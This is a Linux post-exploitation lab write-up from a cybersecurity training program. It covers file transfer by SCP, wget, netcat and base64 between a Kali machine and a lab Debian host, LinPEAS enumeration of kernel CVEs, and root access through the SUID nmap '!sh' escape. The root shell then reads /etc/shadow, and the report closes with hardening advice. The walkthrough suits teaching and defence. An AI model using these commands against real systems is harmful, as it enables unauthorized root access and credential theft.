# 🐧 Linux File Transfer & Privilege Escalation Report (`LinPEAS & SUID Nmap`)

**Security Assessor:** Rawan Semrin  
**Program:** NCSC — Masar Cybersecurity Training (Post-Exploitation & Linux Privilege Escalation)  
**Target Host:** Bazaarjo Legacy Debian Server (`10.10.10.129` — `Linux debian 2.6.32-5-amd64 x86_64`)  
**Attack Platform:** Kali Linux (`10.10.10.128`)  
**Classification:** `TLP:WHITE` — Educational & Offensive Security Portfolio Case Study  

---

## 1. Task 1: Multi-Vector File Transfer Assessment

To replicate adversary file-staging capabilities across restricted network segments, four distinct file transfer mechanisms (`SCP`, `HTTP/Wget`, `Netcat`, and `Base64`) were validated between Kali Linux (`10.10.10.128`) and the target server (`10.10.10.129`).

| Transfer Technique | Attacker Command (`Kali: 10.10.10.128`) | Target Command (`Debian: 10.10.10.129`) | Operational Use Case |
| :--- | :--- | :--- | :--- |
| **1. `SCP` (SSH)** | `scp -o HostKeyAlgorithms=+ssh-rsa task8.txt user@10.10.10.129:/home/user/` | *(Authenticated SSH reception)* | Encrypted transfer when SSH credentials/keys are available. |
| **2. `HTTP` + `Wget`** | `python3 -m http.server 80` | `wget http://10.10.10.128/task8.txt` | Rapid payload pull over standard outbound web ports (`80/443`). |
| **3. `Netcat` (`nc`)** | `nc 10.10.10.129 1234 < task8.txt` | `nc -l -p 1234 > task8_nc.txt` | Raw TCP socket streaming when HTTP/SSH clients are absent. |
| **4. `Base64` Encoding** | `base64 task8.txt` | `echo "<BASE64_STRING>" \| base64 -d > task8_b64.txt` | Text-only clipboard/shell transfer bypassing binary network filters. |

<p align="center">
  <img src="images/01-scp-file-transfer.png" alt="File Transfer via SCP with Legacy RSA Key Support" width="850" />
</p>
<p align="center">
  <img src="images/02-http-wget-file-transfer.png" alt="File Retrieval via Python HTTP Server and Wget" width="850" />
</p>
<p align="center">
  <img src="images/03-base64-file-transfer.png" alt="Base64 File Decoding and Verification on Target" width="850" />
</p>
---

## 2. Task 2: `LinPEAS` Enumeration & `root` Privilege Escalation

### 2.1 `LinPEAS` Deployment & Kernel Vulnerability Analysis
Transferred `linpeas.sh` (`1,009 KB`) via `SCP` and executed full local enumeration on `10.10.10.129` (`Linux debian 2.6.32-5-amd64`):

```bash
scp -o HostKeyAlgorithms=+ssh-rsa linpeas.sh user@10.10.10.129:/home/user/
ssh -o HostKeyAlgorithms=+ssh-rsa user@10.10.10.129 "chmod +x linpeas.sh && ./linpeas.sh > output.txt"
grep -iC 3 "Exploit" output.txt
```

* **Kernel Findings (`34` Potential CVEs Identified):**
  * **`CVE-2016-5195` (`Dirty COW`):** Race condition in Linux kernel memory subsystem (`2.6.22`–`4.x`) enabling local privilege escalation.
  * **`CVE-2010-3904` (`RDS` Protocol):** Local privilege escalation via Reliable Datagram Sockets (`2.6.30`–`2.6.36`).
  * **`CVE-2010-3437` / `CVE-2010-2959` / `CVE-2013-0268`:** Additional kernel-level local privilege escalation vectors.

<p align="center">
  <img src="images/04-linpeas-upload-scp.png" alt="Transferring LinPEAS Enumeration Script via SCP" width="850" />
</p>
<p align="center">
  <img src="images/05-linpeas-kernel-exploits.png" alt="LinPEAS Kernel Version and CVE Exploit Identification" width="850" />
</p>

### 2.2 `SUID` Binary Abuse & `root` Shell Exploitation (`Nmap 5.00`)
In addition to kernel vulnerabilities, `LinPEAS` flagged a critical misconfiguration under **SUID Binaries (`MITRE ATT&CK T1548.001`)**: `/usr/bin/nmap` (`v5.00`, Aug 2009) was owned by `root` with the `SUID` bit enabled (`-rwsr-xr-x`). Because legacy Nmap `2.02–5.21` includes an interactive shell escape (`!sh`), root privileges were obtained deterministically without risking kernel panics:

```bash
user@debian:~$ nmap --interactive
nmap> !sh
sh-4.1# id
uid=1000(user) gid=1000(user) euid=0(root) groups=0(root),1000(user)
sh-4.1# cat /etc/shadow | head -n 3
```

<p align="center">
  <img src="images/06-suid-nmap-root-escalation.png" alt="Root Privilege Escalation via SUID Nmap Interactive Shell" width="850" />
</p>

---

## 3. Remediation & Hardening Recommendations

1. **Strip Unjustified `SUID` Bits (`MITRE T1548.001`):** Immediately remove the `SUID` bit from `/usr/bin/nmap` (`chmod u-s /usr/bin/nmap`) and audit all `SUID/SGID` binaries across the filesystem (`find / -perm -4000 2>/dev/null`).
2. **Kernel & OS Lifecycle Upgrade:** Upgrade the end-of-life Debian `2.6.32` kernel and OpenSSH server to a modern, supported release to remediate `Dirty COW` (`CVE-2016-5195`), `RDS` (`CVE-2010-3904`), and weak `ssh-rsa` cryptographic algorithms.
3. **Egress Filtering & File Transfer Controls:** Enforce strict outbound firewall egress rules (`TCP/80`, `TCP/443`, arbitrary high ports) and monitor process execution of `nc`, `wget`, and `curl` via `auditd`/EDR.
